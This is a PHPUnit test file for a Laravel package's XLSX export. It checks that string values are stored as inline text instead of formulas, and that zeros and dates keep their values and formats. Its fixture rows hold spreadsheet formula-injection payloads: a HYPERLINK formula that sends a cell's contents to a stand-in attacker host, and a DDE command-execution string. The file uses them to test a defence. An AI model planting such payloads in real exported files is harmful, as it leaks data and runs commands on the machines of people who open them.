<?php

namespace audunru\ExportResponse\Tests\Unit;

use audunru\ExportResponse\Tests\TestCase;
use DateTimeImmutable;
use Illuminate\Support\Facades\File;
use Illuminate\Support\LazyCollection;
use Illuminate\Testing\TestResponse;
use ZipArchive;

class CollectionToXlsxTest extends TestCase
{
    private const ROWS = [
        ['id' => 1, 'name' => '=HYPERLINK("https://evil.example/?x="&A1,"Click")', '=key' => 'Navn', 'amount' => -5, 'meta' => null],
        ['id' => 2, 'name' => "+cmd|' /C calc'!A0", '=key' => '=1+1', 'amount' => 10, 'meta' => null],
    ];

    public function test_it_writes_strings_as_text_cells()
    {
        $response = new TestResponse(collect(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_writes_strings_as_text_cells_from_lazy_collection()
    {
        $response = new TestResponse(LazyCollection::make(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_keeps_zero_values()
    {
        $response = new TestResponse(collect([['int' => 0, 'float' => 0.0, 'string' => '0', 'false' => false]])->toXlsx('filename.xlsx'));

        $sheet = $this->getXlsxPart($response->streamedContent(), 'xl/worksheets/sheet1.xml');

        $this->assertMatchesRegularExpression('~<c r="A2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="B2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="C2"[^>]*><is><t>0</t></is></c>~', $sheet);
        $this->assertStringNotContainsString('r="D2"', $sheet);
    }

    public function test_it_writes_dates_with_a_date_format()
    {
        $response = new TestResponse(collect([
            ['date' => new DateTimeImmutable('2026-01-02'), 'datetime' => new DateTimeImmutable('2026-01-02 13:14:15')],
        ])->toXlsx('filename.xlsx'));
        $content = $response->streamedContent();

        $this->assertSame(['46024', 'yyyy-mm-dd'], $this->getValueAndFormat($content, 'A2'));
        $this->assertSame(['46024.5515625', 'yyyy-mm-dd hh:mm:ss'], $this->getValueAndFormat($content, 'B2'));
    }

    private function getValueAndFormat(string $content, string $reference): array
    {
        $sheet = simplexml_load_string($this->getXlsxPart($content, 'xl/worksheets/sheet1.xml'));
        $styles = simplexml_load_string($this->getXlsxPart($content, 'xl/styles.xml'));
        $sheet->registerXPathNamespace('x', 'http://schemas.openxmlformats.org/spreadsheetml/2006/main');
        $styles->registerXPathNamespace('x', 'http://schemas.openxmlformats.org/spreadsheetml/2006/main');

        $cell = $sheet->xpath("//x:c[@r='$reference']")[0];
        $formatId = (string) $styles->cellXfs->xf[(int) $cell['s']]['numFmtId'];
        $format = $styles->xpath("//x:numFmt[@numFmtId='$formatId']")[0] ?? null;

        return [(string) $cell->v, (string) ($format['formatCode'] ?? '')];
    }

    private function getXlsxPart(string $content, string $name): string
    {
        $filename = tempnam(sys_get_temp_dir(), '');
        File::put($filename, $content);
        $zip = new ZipArchive;
        $zip->open($filename);
        $part = $zip->getFromName($name);
        $zip->close();

        return $part;
    }

    private function assertXlsxHasNoFormulasAndKeepsValues(string $content): void
    {
        $sheet = $this->getXlsxPart($content, 'xl/worksheets/sheet1.xml');

        $this->assertStringNotContainsString('<f>', $sheet);

        // Read the XML, because the openspout reader also converts strings that start with "=" into formulas
        foreach (['=key', '=HYPERLINK("https://evil.example/?x="&A1,"Click")', "+cmd|' /C calc'!A0", '=1+1'] as $value) {
            $this->assertStringContainsString('t="inlineStr"><is><t>'.htmlspecialchars($value, ENT_QUOTES).'</t></is>', $sheet);
        }
        $this->assertStringContainsString('<v>-5</v>', $sheet);
    }
}
